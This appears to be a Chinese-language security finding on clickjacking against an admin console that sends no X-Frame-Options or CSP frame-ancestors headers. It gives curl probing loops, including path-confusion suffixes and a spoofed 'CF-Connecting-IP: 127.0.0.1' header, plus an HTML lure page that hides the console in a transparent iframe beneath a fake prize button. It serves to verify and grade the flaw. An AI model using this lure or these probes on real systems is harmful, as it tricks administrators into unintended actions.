# 点击劫持：控制台缺失反嵌入响应头（X-Frame-Options / CSP frame-ancestors）

## 1. 缺陷本质

控制台 HTML 响应只带内容协商类头，不带任何"拒绝被嵌入"策略：

```
HTTP/1.1 200
Content-Type: text/html
Content-Language: en-US
Vary: accept-encoding
Last-Modified: Mon, 26 Oct 2026 12:48:44 GMT
（无 X-Frame-Options / 无 Content-Security-Policy / 无 X-Content-Type-Options）
```

浏览器因此允许任意 Origin 的页面用 <iframe> 嵌入控制台。攻击者在 iframe 上叠透明层 +
诱饵按钮，把管理员的点击"重定向"到控制台里的真实按钮位置。

## 2. 复现（零凭据，只读）

```bash
T=https://<TARGET>
for p in / /login /devices /apps /users /home /index.html '/?x=1' // /index.html/ /;.css /login;.css; do
  echo "===== $p"
  curl -sk --noproxy '*' -D - -o /dev/null "$T$p" \
    | grep -iE '^HTTP/|^content-type:|^x-frame-options:|^content-security-policy:|^x-content-type-options:'
done
```

判据：每个 200 + text/html 响应都缺 XFO 且 CSP 无 frame-ancestors ⇒ 成立。
出现任意一条 XFO=DENT/SAMEORIGIN 或 CSP frame-ancestors 'self'/'none' ⇒ 证伪。

对照（证明边缘层有能力加头）：

```bash
curl -sk --noproxy '*' -D - -o /dev/null -H 'CF-Connecting-IP: 127.0.0.1' "$T/" | grep -i x-frame
# 返回 CDN 403 拦截页，若该页带 X-Frame-Options: SAMEORIGIN 而业务页没有，即配置漏加
```

## 3. 攻击页面 PoC

```html
<!doctype html>
<html><head><meta charset="utf-8"><title>领取奖励</title></head>
<body style="margin:0;font-family:sans-serif">
  <!-- 控制台以近乎透明的方式铺满，位置对齐到"删除用户/改密码"这类按钮 -->
  <iframe src="https://<TARGET>/login" width="1200" height="800"
          style="opacity:0.01;position:absolute;top:0;left:0;z-index:10;border:0"></iframe>

  <div style="position:relative;z-index:11;padding:40px">
    <h2>恭喜，您获得一次抽奖机会</h2>
    <!-- 视觉上的按钮位置必须与 iframe 内目标按钮像素对齐 -->
    <button style="position:absolute;top:300px;left:400px;width:200px;height:48px;
                   background:#e4393c;color:#fff;border:0;font-size:18px">立即领取</button>
  </div>
</body></html>
```

浏览器复核时注意：Chrome 需 `--ignore-certificate-errors`，Playwright 需
`new_context(ignore_https_errors=True)`。有防护时 iframe 区域显示 "refused to connect"。

## 4. 影响与定级

- 只能诱导已登录管理员执行点击，**不能读取同源内容** —— localStorage 中的会话 token 拿不到。
- 因此典型定级 low；若控制台存在"一键删用户/改密码/加管理员/导出全量"且无二次确认，可上调 medium。
- 若控制台关键操作需再次输入口令（confirm 层），实际可利用性显著下降。

## 5. 证伪与常见误判

| 现象 | 结论 |
|---|---|
| 某条路径出现 XFO 或 CSP frame-ancestors | 本条在该路径不成立，需逐路径确认 |
| 只测 `/` 或只测 `/login` | 可能漏配单点，结论不可靠 |
| 用 HEAD 抓到"无头" | 假阴性，改用 GET |
| CSP 只有 default-src，无 frame-ancestors | 不防嵌入，仍成立 |
| 浏览器渲染失败（证书/CORP） | 不代表不成立，以响应头判据为准 |
| 响应为 JSON / 3xx | 本条不适用 |
| 多次请求结果不一致（多 CDN POP） | 取多数/多轮确认，避免单次误判 |